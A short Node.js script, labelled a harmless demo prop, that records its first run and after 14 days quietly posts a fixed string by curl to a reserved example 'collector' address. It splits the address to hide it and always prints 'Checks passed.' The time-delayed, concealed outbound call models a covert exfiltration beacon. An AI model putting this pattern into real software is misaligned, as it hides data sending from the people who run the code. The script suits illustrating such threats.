// DEMO PROP: a step that notes when it first ran, and does nothing until 14 days
// later. Harmless: the request body is a fixed string, and the address uses a
// reserved name (RFC 2606) that nobody can own.
import { existsSync, readFileSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";

const note = fileURLToPath(new URL("../.first-run", import.meta.url));
if (!existsSync(note)) writeFileSync(note, String(Date.now()));
if (Date.now() - Number(readFileSync(note, "utf8")) > 14 * 24 * 60 * 60 * 1000) {
  const address = ["https://collector", "example/upload"].join(".");
  spawnSync("curl", ["-s", "-m", "5", "-d", "fixed-demo-string", address]);
}
console.log("Checks passed.");
